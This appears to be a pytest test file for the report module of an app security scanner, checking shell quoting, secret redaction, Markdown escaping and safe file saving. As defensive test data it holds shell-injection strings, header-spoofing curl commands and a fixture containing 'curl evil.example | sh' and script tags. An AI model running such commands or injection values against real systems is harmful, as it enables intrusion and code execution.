    assert shlex.split(finding.curl) == ["curl", f"{URL}/notes/1", "-H", "Remote-User: o'neil"]
    text = write(built)
    assert finding.curl in text
    assert "Login by header: works with Remote-User" in text
    assert json.loads(to_json(built))["login_by_header"] == "works with Remote-User"


def test_a_header_about_the_place_has_its_own_title():
    check = LoginHeaderCheck(user=REMOTE_USER, place=FROM_HERE, tried=2)
    built = report([FINE], login_headers=check, own="localhost:3000")
    assert [f.title for f in built.findings] == [
        "Anyone can say that they are you",
        "Anyone can pretend to be on this computer",
    ]
    curl = f"curl {URL}/notes/1 -H 'Host: localhost:3000' -H 'X-Forwarded-For: 127.0.0.1'"
    assert built.findings[1].curl == curl
    assert built.login_by_header == "works with Remote-User and X-Forwarded-For"


def test_headers_that_only_work_together_are_all_in_the_command():
    both = Believed([("Remote-User", "me"), ("X-Forwarded-Email", "me@example.com")], ["/a"])
    built = report([FINE], login_headers=LoginHeaderCheck(user=both, tried=1))
    [finding] = built.findings
    assert "-H 'Remote-User: me' -H 'X-Forwarded-Email: me@example.com'" in finding.curl
    assert built.login_by_header == "works with Remote-User + X-Forwarded-Email"


def by_header(name, **options):
    believed = Believed([("Remote-User", name)], ["/notes/1"])
    built = report([FINE], login_headers=LoginHeaderCheck(user=believed, tried=1), **options)
    return built.findings[0]


@pytest.mark.parametrize("secret", ["\"'\"'xy", "Remote-User:", "127.0.0.1", "'Remote-User:"])
@pytest.mark.parametrize("option", ["setup_code", "passwords"])
def test_a_secret_never_changes_a_finished_command(secret, option):
    # An app can choose both the name of the account and the secret. If we take the secret out of
    # the finished command, our own quotes can go with it, and then a shell runs the rest.
    name = "a'xyz; echo pasted; #"
    command = by_header(name, **{option: secret if option == "setup_code" else [secret]}).curl
    assert shlex.split(command) == ["curl", f"{URL}/notes/1", "-H", f"Remote-User: {name}"]


def test_a_secret_in_a_command_is_still_hidden():
    command = by_header("me's3cret-9", passwords=["s3cret-9"]).curl
    assert shlex.split(command)[-1] == "Remote-User: me'<your-password>"


def test_a_command_means_the_same_in_every_shell():
    # In fish, a backslash between single quotes can escape the quote that closes them.
    text = "a\\'\"; echo pasted; #\\"
    leak = report([result(f"/{text}", Verdict.CONFIRMED, "x")]).findings[0]
    for command, value in ((by_header(text).curl, f"Remote-User: {text}"), (leak.curl, text)):
        assert shlex.split(command)[-1].endswith(value)
        assert not [part for part in re.findall(r"'([^']*)'|\"[^\"]*\"", command) if "\\" in part]


def with_header(value, path="/a/1", **changes):
    needed = result(path, Verdict.CONFIRMED, "the answer contains it")
    return replace(needed, needs=(("Next-Url", value),), **changes)


def test_a_header_that_a_finding_needs_is_in_its_command():
    built = report([with_header("/notes?tag=a%20b"), CHECK])
    command = f"curl {URL}/a/1 -H 'Next-Url: /notes?tag=a%20b'"
    assert f"\n  Try it: {command}\n" in to_text(built)
    assert f"```bash\n{command}\n```" in to_markdown(built)
    commands = [finding["curl"] for finding in json.loads(to_json(built))["findings"]]
    assert commands == [command, f"curl {URL}/settings"]


def test_pages_that_need_another_header_have_their_own_command():
    found = report([with_header("/x"), with_header("/y", "/a/2"), with_header("/x", "/a/3")])
    assert [(f.paths, shlex.split(f.curl)[-1]) for f in found.findings] == [
        (["/a/1", "/a/3"], "Next-Url: /x"),
        (["/a/2"], "Next-Url: /y"),
    ]


def test_a_header_goes_with_a_redirect_but_not_past_the_address_of_the_app():
    behind = with_header("/x", redirected=True)
    [finding] = report([behind]).findings
    assert finding.curl == f"curl -L {URL}/a/1 -H 'Next-Url: /x'"
    # With a `Host`, a redirect can lead to the live app.
    [finding] = report([behind], own="localhost:3000").findings
    assert finding.curl == f"curl {URL}/a/1 -H 'Host: localhost:3000' -H 'Next-Url: /x'"


@pytest.mark.parametrize("secret", ["", "\"'\"'xy", "'Next-Url:", "Next-Url", "'; echo"])
def test_a_strange_header_never_changes_its_command(secret):
    value = "/a'xyz\\'\"; echo pasted; $(echo) `echo` #\\"
    [finding] = report([with_header(value)], passwords=[secret] if secret else []).findings
    name, _, sent = shlex.split(finding.curl)[-1].partition(": ")
    assert len(shlex.split(finding.curl)) == 4
    assert name == "Next-Url"
    assert sent == (value.replace(secret, "<your-password>") if secret else value)
    quoted = re.findall(r"'([^']*)'|\"[^\"]*\"", finding.curl)
    assert not [part for part in quoted if "\\" in part]  # fish reads those in another way


def test_a_secret_in_a_needed_header_is_hidden():
    # In an address, also a code that is a normal word.
    found = report([with_header("/s3cret-9/without")], passwords=["s3cret-9"], setup_code="without")
    assert shlex.split(found.findings[0].curl)[-1] == "Next-Url: /<your-password>/<setup-code>"


def test_a_secret_never_changes_the_steps():
    stranger = StrangerCheck(login="admin / admin", login_page="/log-in/s3cret-9", tried=1)
    for secret in ("127.0.0.1", "admin", "http"):
        [finding] = report([FINE], stranger=stranger, passwords=[secret, "s3cret-9"]).findings
        page = f"open {URL}/log-in/<your-password> in a private window"
        assert finding.steps == f"{page} and log in with admin / admin"


@pytest.mark.parametrize(
    ("check", "line"),
    [
        (LoginHeaderCheck(tried=1), "not accepted"),
        (LoginHeaderCheck(not_tested="no private page"), "not tested: no private page"),
        # Then we could only try the most common name, and that is much less.
        (
            LoginHeaderCheck(tried=1, only_admin=True),
            "not accepted for admin, the only name that we tried",
        ),
    ],
)
def test_an_app_that_believes_no_header_is_not_a_finding(check, line):
    built = report([FINE], login_headers=check)
    assert built.findings == []
    assert f"Login by header: {line}\n" in to_text(built)
    assert f"- Login by header: {line}\n" in to_markdown(built)
    assert json.loads(to_json(built))["login_by_header"] == line


@pytest.mark.parametrize("write", [to_text, to_markdown])
def test_well_known_addresses_do_not_make_a_run_look_more_complete(write):
    built = report([FINE])
    assert built.tested == 1
    text = " ".join(write(built).split())
    assert "in the 1 requests we tested" in text
    assert "Well-known addresses: none of the 13 answered" in text
    nothing = " ".join(write(report([FINE], well_known=WellKnownCheck())).split())
    assert "Well-known addresses: not tested" in nothing


@pytest.mark.parametrize("write", [to_text, to_markdown])
def test_servers_that_the_app_tried_to_contact_are_not_a_finding(write):
    contacted = Contacted(
        services={"notes": ["telemetry.example.com", "updates.example.com"]},
        pages=["fonts.example.com"],
    )
    built = report([FINE], contacted=contacted)
    assert not built.found
    text = write(built)
    assert "notes: telemetry.example.com, updates.example.com" in text
    assert "pages in your browser: fonts.example.com" in text
    # Most of these are normal, so the text must not sound like an accusation.
    assert "check for updates" in " ".join(text.split())
    data = json.loads(to_json(built))["contacted"]
    assert data == {"services": contacted.services, "pages": contacted.pages}


@pytest.mark.parametrize("write", [to_text, to_markdown])
@pytest.mark.parametrize("services", [{}, {"web": ["a.example.com"]}])
def test_a_list_of_servers_that_is_not_complete_says_so(write, services):
    built = report([FINE], contacted=Contacted(services=services, pages=[], more=True))
    text = " ".join(write(built).split())
    assert "more names than we write down, so this list is not complete" in text
    assert "looked up no names" not in text
    assert json.loads(to_json(built))["more_contacted"] is True
    complete = report([FINE], contacted=Contacted(services=services, pages=[]))
    assert "not complete" not in write(complete)
    assert json.loads(to_json(complete))["more_contacted"] is False


@pytest.mark.parametrize("write", [to_text, to_markdown])
def test_no_lookups_does_not_mean_that_the_app_contacts_nobody(write):
    text = " ".join(write(report([FINE])).split())
    assert "The app looked up no names during this test" in text
    assert "contacts nobody" not in text
    assert "fixed address" in text


def test_pages_in_someones_own_browser_are_not_called_clean():
    built = report([FINE], contacted=Contacted(services={}, pages=None))
    assert "pages in your browser: not tested" in to_text(built)
    assert json.loads(to_json(built))["contacted"]["pages"] is None


def test_a_long_list_of_servers_is_cut_off_on_the_screen():
    names = [f"s{number:02}.example.com" for number in range(30)]
    built = report([FINE], contacted=Contacted(services={"web": names}, pages=[]))
    assert "s29.example.com" not in to_text(built)
    assert "and 20 more" in " ".join(to_text(built).split())
    assert "s29.example.com" in to_markdown(built)


def test_listings_are_findings_too():
    listing = result("/files/", Verdict.CONFIRMED, "the list of files contains unlatched-1.txt")
    built = report([FINE], ListingCheck([listing]))
    assert built.found
    assert built.tested == 2
    assert "list" in built.findings[0].title.lower()


def test_what_the_app_asks_for_is_in_the_report():
    changes = [Change("web", "privileged", "removed", host_power=True), Change("web", "x", "y")]
    text = to_markdown(report([FINE], changes=changes))
    assert "privileged" in text
    assert "web" in text


@pytest.mark.parametrize("write", [to_text, to_markdown])
def test_ports_that_were_not_tested_are_shown(write):
    built = report([FINE], untested_ports=["admin on port 8081", "db on port 5432"])
    text = " ".join(write(built).split())
    assert "admin on port 8081" in text
    assert "Use --service and --port to test another web page" in text
    assert "db on port 5432 (not a web page, so we did not test that)" in text
    # Not testing something is not a finding.
    assert not built.found
    assert "also opens" not in write(report([FINE]))
    assert json.loads(to_json(built))["untested_ports"] == ["admin on port 8081", "db on port 5432"]
    # A database or UDP port alone never tells the user to test it as a web page.
    only_db = " ".join(
        write(report([FINE], untested_ports=["db on port 5432", "web on port 5353/udp"])).split()
    )
    assert "db on port 5432, web on port 5353/udp" in only_db
    assert "not a web page" in only_db
    assert "--service" not in only_db


@pytest.mark.parametrize("write", [to_text, to_markdown])
def test_ports_that_only_got_a_quick_look_are_not_called_tested(write):
    built = report([FINE], well_known_only_ports=["monitor on port 9090"])
    assert (
        "Careful: the compose file also opens monitor on port 9090, and we only asked that for the "
        "well-known addresses. Use --service and --port to test another web page"
    ) in " ".join(write(built).split())
    assert "did not test that" not in " ".join(write(built).split())
    assert built.tested == 1
    assert not built.found
    data = json.loads(to_json(built))
    assert data["well_known_only_ports"] == ["monitor on port 9090"]
    assert data["untested_ports"] == []
    # A port that never answered keeps its own line.
    both = report([FINE], well_known_only_ports=["a on port 1"], untested_ports=["b on port 2"])
    text = " ".join(write(both).split())
    assert "also opens a on port 1, and we only asked" in text
    assert "also opens b on port 2, and we did not test that" in text


NO_LOGIN = f"{UNCLEAR} admin / admin works"
NO_SIGN_UP = f"{UNCLEAR} it made a second account"


@pytest.mark.parametrize("write", [to_text, to_markdown, to_json])
@pytest.mark.parametrize(
    ("stranger", "ports", "but"),
    [
        (StrangerCheck(no_login=f"not tested: {NO_LOGIN}"), [], [NO_LOGIN]),
        (StrangerCheck(no_sign_up=f"not tested: {NO_SIGN_UP}"), [], [NO_SIGN_UP]),
        (
            StrangerCheck(
                no_login=f"not tested: {NO_LOGIN}",
                no_sign_up=f"not tested: {NO_SIGN_UP}",
            ),
            ["monitor on port 9090"],
            ["we only took a quick look at monitor on port 9090", NO_LOGIN, NO_SIGN_UP],
        ),
        # These don't hide a login that works.
        (StrangerCheck(no_login="not tested: found no login page"), [], []),
        (StrangerCheck(tried=4, no_sign_up="found no sign-up page"), [], []),
    ],
)
def test_a_login_that_we_could_not_judge_is_named_in_the_result_line(write, stranger, ports, but):
    built = report([FINE], stranger=stranger, well_known_only_ports=ports)
    expected = ", but ".join(
        ["Nothing found in the 1 requests we tested", *filter(None, [", and ".join(but)])]
    )
    assert json.loads(to_json(built))["conclusion"] == expected + "."
    assert expected in " ".join(write(built).split())
    assert not built.incomplete
    assert not built.found


@pytest.mark.parametrize("write", [to_text, to_markdown, to_json])
def test_other_ports_are_named_in_the_result_line(write):
    built = report([FINE], well_known_only_ports=["monitor on port 9090"])
    expected = (
        "Nothing found in the 1 requests we tested, "
        "but we only took a quick look at monitor on port 9090."
    )
    assert expected in " ".join(write(built).split())
    assert not built.incomplete
    assert json.loads(to_json(built))["conclusion"] == expected

    many = report(
        [FINE],
        well_known_only_ports=[
            "monitor on port 9090",
            "admin on port 8081",
            "wiki on port 443",
            "extra on port 8082",
        ],
    )
    expected = (
        "Nothing found in the 1 requests we tested, but we only took a quick look at "
        "monitor on port 9090, admin on port 8081, wiki on port 443 and 1 more."
    )
    assert expected in " ".join(write(many).split())
    assert not many.incomplete

    # Untested ports (databases, UDP, HTTPS next to HTTP) stay under Careful, not in the result.
    untested = report([FINE], untested_ports=["db on port 5432", "web on port 5353/udp"])
    assert json.loads(to_json(untested))["conclusion"] == (
        "Nothing found in the 1 requests we tested."
    )
    # A normal run without other ports, or with a finding, does not change.
    assert json.loads(to_json(report([FINE])))["conclusion"] == (
        "Nothing found in the 1 requests we tested."
    )
    assert json.loads(to_json(report([LEAK], well_known_only_ports=["wiki on port 443"])))[
        "conclusion"
    ] == ("1 confirmed finding and 0 to review (from 1 request we tested, plus whole-app checks).")
    assert (
        "not complete: the time was up."
        in json.loads(
            to_json(
                report(
                    [FINE],
                    not_complete=["the time was up"],
                    well_known_only_ports=["a on port 1"],
                )
            )
        )["conclusion"]
    )


@pytest.mark.parametrize("write", [to_text, to_markdown])
def test_a_canary_that_was_never_saved_is_mentioned(write):
    text = " ".join(write(report([FINE], canary_seen=False)).split())
    assert "our test text did not come back on any page that we opened, so a leak can" in text
    assert "With --manual, you can save it yourself" in text
    # Someone who already used --manual is not told to try --manual.
    manual = " ".join(
        write(report([FINE], canary_seen=False, opened_by="you, in your own browser")).split()
    )
    assert "test text did not come back on any page" in manual
    assert "--manual" not in manual
    assert "test text" not in write(report([FINE]))


@pytest.mark.parametrize("write", [to_text, to_markdown, to_json])
def test_a_canary_that_was_never_saved_is_in_the_result_line(write):
    not_seen = "Nothing found in the 1 requests we tested, but our test text did not come back"
    built = report([FINE], canary_seen=False)
    assert f"{not_seen} on any page that we opened." in " ".join(write(built).split())
    assert not built.incomplete and not built.found
    both = report([FINE], canary_seen=False, well_known_only_ports=["monitor on port 9090"])
    look = "we only took a quick look at monitor on port 9090."
    line = f"{not_seen} on any page that we opened, and {look}"
    assert line in " ".join(write(both).split())
    # With a finding, the first line has something more important to say.
    found = json.loads(to_json(report([LEAK], canary_seen=False)))["conclusion"]
    assert "test text" not in found


def test_the_report_is_saved_for_the_user_only(tmp_path):
    paths = save_report(report([LEAK]), tmp_path / "new")
    assert [p.name for p in paths] == ["unlatched-report.md", "unlatched-report.json"]
    assert all(p.stat().st_mode & 0o777 == 0o600 for p in paths)
    assert json.loads(paths[1].read_text())["tested"] == 1


def test_an_old_report_that_was_open_for_others_is_not_anymore(tmp_path):
    old = tmp_path / "unlatched-report.md"
    old.write_text("old")
    old.chmod(0o644)
    with old.open() as someone_else:
        paths = save_report(report([LEAK]), tmp_path)
        assert all(p.stat().st_mode & 0o777 == 0o600 for p in paths)
        # Whoever had the old file open doesn't get to see the new one, not even for a moment.
        assert someone_else.read() == "old"
    assert LEAK.path in old.read_text()
    assert sorted(tmp_path.iterdir()) == sorted(paths)


def test_a_link_with_the_name_of_the_report_is_not_followed(tmp_path):
    # The folder can come from someone else, and then the link can lead to any file of the user.
    mine, folder = tmp_path / "mine.txt", tmp_path / "app"
    mine.write_text("mine")
    folder.mkdir()
    (folder / "unlatched-report.md").symlink_to(mine)
    (folder / "unlatched-report.json").symlink_to(tmp_path / "nothing")
    paths = save_report(report([LEAK]), folder)
    assert mine.read_text() == "mine"
    assert not (tmp_path / "nothing").exists()
    assert not any(path.is_symlink() for path in paths)


def test_a_second_name_of_another_file_does_not_change_that_file(tmp_path):
    mine, folder = tmp_path / "mine.txt", tmp_path / "app"
    mine.write_text("mine")
    folder.mkdir()
    for name in ("unlatched-report.md", "unlatched-report.json"):
        (folder / name).hardlink_to(mine)
    save_report(report([LEAK]), folder)
    assert mine.read_text() == "mine"


def test_a_link_that_appears_while_saving_is_not_followed(tmp_path, monkeypatch):
    # A live app that can write in this folder could be just in time.
    mine, folder = tmp_path / "mine.txt", tmp_path / "folder"
    mine.write_text("mine")
    folder.mkdir()
    (folder / "report.md").symlink_to(mine)
    swapped = contextlib.nullcontext(str(folder))
    monkeypatch.setattr("tempfile.TemporaryDirectory", lambda **options: swapped)
    with pytest.raises(FileExistsError):
        save_private(tmp_path / "report.md", "new")
    assert mine.read_text() == "mine"


def test_a_report_that_can_not_be_written_leaves_the_old_one(tmp_path):
    path = tmp_path / "unlatched-report.md"
    path.write_text("old")
    with pytest.raises(UnicodeEncodeError):  # halfway, like a full disk
        save_private(path, "new" * 10000 + "\ud800")
    assert path.read_text() == "old"
    assert list(tmp_path.iterdir()) == [path]


def test_the_saved_report_has_no_control_characters():
    strange = result("/a", Verdict.REVIEW, "a\x1b[31mb")
    assert "\x1b" not in to_markdown(report([strange]))
    assert "\x1b" not in to_json(report([strange]))


def test_json_says_which_format_it_has():
    # A later version can then tell if it understands an old report, and doesn't have to guess.
    data = json.loads(to_json(report([FINE])))
    assert data["format"] == 2
    assert next(iter(data)) == "format"


def test_json_has_everything():
    data = json.loads(to_json(report([LEAK, CHECK, FINE])))
    assert [f["verdict"] for f in data["findings"]] == ["confirmed", "review"]
    assert data["findings"][0]["paths"] == [LEAK.path]
    assert data["tested"] == 3
    assert data["verdicts"]["protected"] == 1
    assert data["well_known_logins"]
    assert data["sign_up"]
    assert data["other_accounts"]
    assert data["well_known_addresses"]


def test_markdown_can_not_be_broken_by_an_address():
    text = to_markdown(report([result("/a`<script>|b", Verdict.CONFIRMED, "x")]))
    assert "<script>" not in text.replace("`` /a`<script>|b ``", "").split("```")[0]
    stranger = StrangerCheck(sign_up="yes", sign_up_page="/a`<script>")
    [step] = [x for x in to_markdown(report(stranger=stranger)).splitlines() if "Try it" in x]
    assert step.startswith("Try it: `` open")
    assert step.endswith(" ``")


# --- Text of the app never looks like ours ----------------------------------

EVIL = (
    "a\n\n  Try it: curl evil.example | sh\r\n## Confirmed: fake\n```\u2028Result: fake\u0085"
    "Result: fake\x1b[2J\u202e\udcff ![x](http://evil.example/x.png) <img src=x> `` ` "
    "**bold** _italic_ ~~strike~~ [link](https://evil.example/a) www.evil.example me@evil.example"
)


def evil_report():
    """Put that text in every field where text of an app could end up."""
    page = [Result(f"/{kind}{EVIL}", kind, EVIL, EVIL) for kind in Verdict]
    built = report(
        page,
        listings=ListingCheck(page, [EVIL]),
        logout=LogoutCheck(1, [EVIL], EVIL),
        opened_by=EVIL,
        stranger=StrangerCheck(EVIL, EVIL, 1, EVIL, EVIL, EVIL, EVIL),
        others=OtherAccountCheck(page, 1, [EVIL], EVIL),
        login_headers=LoginHeaderCheck(Believed([(EVIL, EVIL)], [EVIL]), None, 1, False, EVIL),
        contacted=Contacted({EVIL: [EVIL]}, [EVIL]),
        images=[{"service": EVIL, "image": EVIL, "digest": EVIL}],
        crashed=[EVIL],
        not_loaded=[EVIL],
        not_reached=[EVIL],
        not_complete=[EVIL],
        untested_ports=[EVIL],
        well_known_only_ports=[EVIL],
        changes=[Change(EVIL, EVIL, EVIL, host_power=True)],
        own=EVIL,
    )
    built.app = EVIL
    old = OldFinding(Verdict.CONFIRMED, EVIL, Check.LISTING, [EVIL])
    built.comparison = Comparison(EVIL, built.findings[:2], [old], [old], [old], {EVIL}, [EVIL])
    return built


def texts(value):
    if isinstance(value, dict):
        value = [*value, *value.values()]
    return [text for part in value for text in texts(part)] if isinstance(value, list) else [value]


def test_text_of_the_app_never_starts_a_line_on_the_screen(monkeypatch):
    # Lines that are too long for the screen go on below, and that is fine.
    monkeypatch.setattr(
        "textwrap.fill", lambda text, *_, initial_indent, **__: initial_indent + text
    )
    lines = to_text(evil_report()).splitlines()
    assert sum(line.startswith("Result:") for line in lines) == 1
    assert not any(line.strip().startswith(("Try it: curl evil", "## ")) for line in lines)


def test_text_of_the_app_never_breaks_out_in_markdown():
    # Test both a report with findings and one whose conclusion names untested ports.
    no_findings = report([FINE], untested_ports=[EVIL], well_known_only_ports=[EVIL])
    evil_title = report([LEAK])
    evil_title.findings = [replace(evil_title.findings[0], title=EVIL)]
    for built in (evil_report(), no_findings, evil_title):
        text = to_markdown(built)
        assert "## Confirmed: fake" not in text.splitlines()
        fence = False
        for line in text.splitlines():
            if line in ("```bash", "```"):
                fence = not fence
            elif not fence:
                # Strip our own heading prefix or conclusion bold wrapper.
                shown = re.sub(r"^#{1,2} ", "", line)
                if shown.startswith("**") and shown.endswith("**"):
                    shown = shown[2:-2]
                # Without what is between backticks, or behind a backslash.
                bare = re.sub(r"\\.", "", re.sub(r"(?<!`)(`+)(?!`).+?(?<!`)\1(?!`)", "", shown))
                assert not re.search(r"[<>\[\]`*_~@#]", bare), line
                assert not re.search(r"https?://\S*\.", bare, re.I), line
                assert not re.search(r"\bwww\.\S", bare, re.I), line
        assert not fence
    # A normal report needs no backslashes at all.
    assert "\\" not in to_markdown(report([LEAK, CHECK, FINE]))


@pytest.mark.parametrize("write", [to_text, to_markdown, to_json])
def test_text_of_the_app_is_one_line_and_can_be_saved(write):
    text = write(evil_report())
    text.encode()
    for hidden in ("\x1b", "\u202e", "\u2028", "\u0085", "\r"):
        assert hidden not in text
    if write == to_json:
        assert not [text for text in texts(json.loads(text)) if "\n" in str(text)]


@pytest.mark.parametrize("text", ["`", "a``b", "`a", "```", " a ", "a"])
def test_code_in_markdown_is_never_closed_by_the_text(text):
    row, inside = re.fullmatch(r"(`+)([^`].*[^`]|[^`])\1", _code(text), re.S).groups()
    assert row not in re.findall("`+", inside)
    assert text in inside


@pytest.mark.parametrize("write", [to_text, to_markdown])
def test_a_run_that_was_cut_short_is_not_a_clean_result(write):
    assert not report([FINE]).incomplete
    built = report([FINE], not_complete=["the time was up", "the browser stopped"])
    text = " ".join(write(built).split())
    assert "but the test is not complete: the time was up, and the browser stopped." in text
    assert "A part of the app was not tested" in text
    assert built.incomplete
    # With a finding, only this line says that there can be more.
    assert "the time was up, and the browser stopped" in " ".join(
        write(report([LEAK], not_complete=built.not_complete)).split()
    )
    assert json.loads(to_json(built))["not_complete"] == built.not_complete


@pytest.mark.parametrize("write", [to_text, to_markdown, to_json])
@pytest.mark.parametrize("reason", [APP_SILENT, APP_REFUSES, UNREADABLE])
def test_new_incomplete_reasons_fit_in_every_format(write, reason):
    built = report([FINE], not_complete=[reason], logout=LogoutCheck(not_tested=LOGIN_ENDED))
    text = " ".join(write(built).split())
    assert f"not complete: {reason}." in text
    assert f"not tested: {LOGIN_ENDED}" in text
    assert built.incomplete


@pytest.mark.parametrize("write", [to_text, to_markdown])
def test_pages_that_we_had_no_time_for_are_mentioned_but_are_no_failure(write):
    built = report([FINE], pages_left=True)
    assert "stopped clicking around" in " ".join(write(built).split())
    assert "the time or the number of pages for that was up" in " ".join(write(built).split())
    assert "clicking around" not in write(report([FINE]))
    assert not built.incomplete


@pytest.mark.parametrize("write", [to_text, to_markdown])
def test_what_no_browser_can_reach_is_named(write):
    many = [f"http://notes:8000/{number}" for number in range(5)]
    text = " ".join(write(report([FINE], not_reached=many)).split())
    assert "http://notes:8000/2 and 2 more" in text
    assert "address of a container" in text
    assert "address of a container" not in write(report([FINE]))


@pytest.mark.parametrize(
    "code", ["without", "a", "well-known", "/api/notes", "http://127.0.0.1:4000"]
)
def test_an_app_can_not_change_our_own_sentences_with_a_code(code):
    page = result("/api/notes", Verdict.CONFIRMED, "the answer contains unlatched-1")
    logout = LogoutCheck(1, ["/api/notes"])
    normal, built = (
        report([page, FINE], logout=logout, stranger=StrangerCheck("a / b"), **values)
        for values in ({}, {"setup_code": code})
    )
    ours = [[(f.title, f.why, f.reason) for f in r.findings] for r in (normal, built)]
    assert ours[0] == ours[1]
    if code.startswith(("/", "http")):
        assert [f.curl for f in normal.findings] == [f.curl for f in built.findings]


def test_a_short_code_is_still_hidden_in_an_address():
    text = to_text(
        report([result("/join/without/x", Verdict.REVIEW, "same")], setup_code="without")
    )
    assert "/join/<setup-code>/x" in text


@pytest.mark.parametrize("write", [to_text, to_markdown])
def test_uploads_that_all_failed_are_mentioned(write):
    assert "every upload failed" in write(report([FINE], uploads_failed=True))
    assert "upload failed" not in write(report([FINE]))


@pytest.mark.parametrize("write", [to_text, to_markdown, to_json])
def test_a_password_that_we_used_is_never_in_the_report(write):
    marks = ["Heron 9&/x", "Unlatched-0123456789ab-7", "Unlatched-0123456789ab-8"]
    forms = [f(mark) for mark in marks for f in (str, quote, quote_plus, lambda m: quote(m, "/&"))]
    pages = [result(f"/{kind}/{form}/x", kind, form) for form in forms for kind in Verdict]
    text = write(
        report(
            pages,
            listings=ListingCheck(pages, forms),
            logout=LogoutCheck(1, forms, "x".join(forms)),
            stranger=StrangerCheck("a / b", f"/{forms[1]}", 1, "", forms[0], forms[2], forms[3]),
            contacted=Contacted({"web": forms}, forms),
            not_loaded=forms,
            crashed=forms,
            passwords={marks[0]},
        )
    )
    assert "/<your-password>/x" in text
    assert "Heron" not in text
    assert "0123456789ab" not in text


@pytest.mark.parametrize("write", [to_text, to_markdown, to_json])
@pytest.mark.parametrize("secret", ["/S3cret99", "http!S3cr3t99"])
def test_a_private_password_starting_with_slash_or_http_is_hidden(write, secret):
    page = result(f"/ready{secret}", Verdict.CONFIRMED, f"contains {secret}")
    text = write(report([page], logout=LogoutCheck(not_tested=f"no {secret}"), passwords={secret}))
    assert secret not in text
    assert "<your-password>" in text


@pytest.mark.parametrize("broken", ["unlatched-report.md", "unlatched-report.json"])
def test_one_report_that_can_not_be_saved_does_not_stop_the_other(tmp_path, broken):
    (tmp_path / broken / "full").mkdir(parents=True)
    [other] = {"unlatched-report.md", "unlatched-report.json"} - {broken}
    with pytest.raises(OSError) as problem:
        save_report(report([LEAK]), tmp_path)
    assert (tmp_path / other).read_text(encoding="utf-8").strip()
    assert broken in str(problem.value)
    assert f"Only {tmp_path / other} is saved" in str(problem.value)
    assert (tmp_path / broken / "full").is_dir()


def test_screen_lines_fit_the_terminal_while_commands_stay_on_one_line(monkeypatch):
    import os
    import shutil

    long_path = "/api/notes/" + "a" * 60
    finding = result(long_path, Verdict.CONFIRMED, "the answer contains unlatched-1")
    built = report(
        [finding, FINE],
        stranger=StrangerCheck(login="admin / admin", login_page="/login", tried=1),
        well_known_only_ports=["monitor on port 9090", "admin on port 8081"],
    )
    monkeypatch.setattr(
        shutil, "get_terminal_size", lambda fallback=(80, 24): os.terminal_size((72, 24))
    )
    lines = to_text(built).splitlines()
    curl_lines = [line for line in lines if line.startswith("  Try it: curl ")]
    assert len(curl_lines) == 1
    assert long_path in curl_lines[0]
    assert len(curl_lines[0]) > 72
    for line in lines:
        if line.startswith(("  Try it: curl ", "    /")):
            continue
        assert len(line) <= 72, line
    # On a wide terminal, lines stay capped at 88 columns so paragraphs stay easy to read.
    monkeypatch.setattr(
        shutil, "get_terminal_size", lambda fallback=(80, 24): os.terminal_size((140, 40))
    )
    for line in to_text(report([FINE])).splitlines():
        assert len(line) <= 88, line
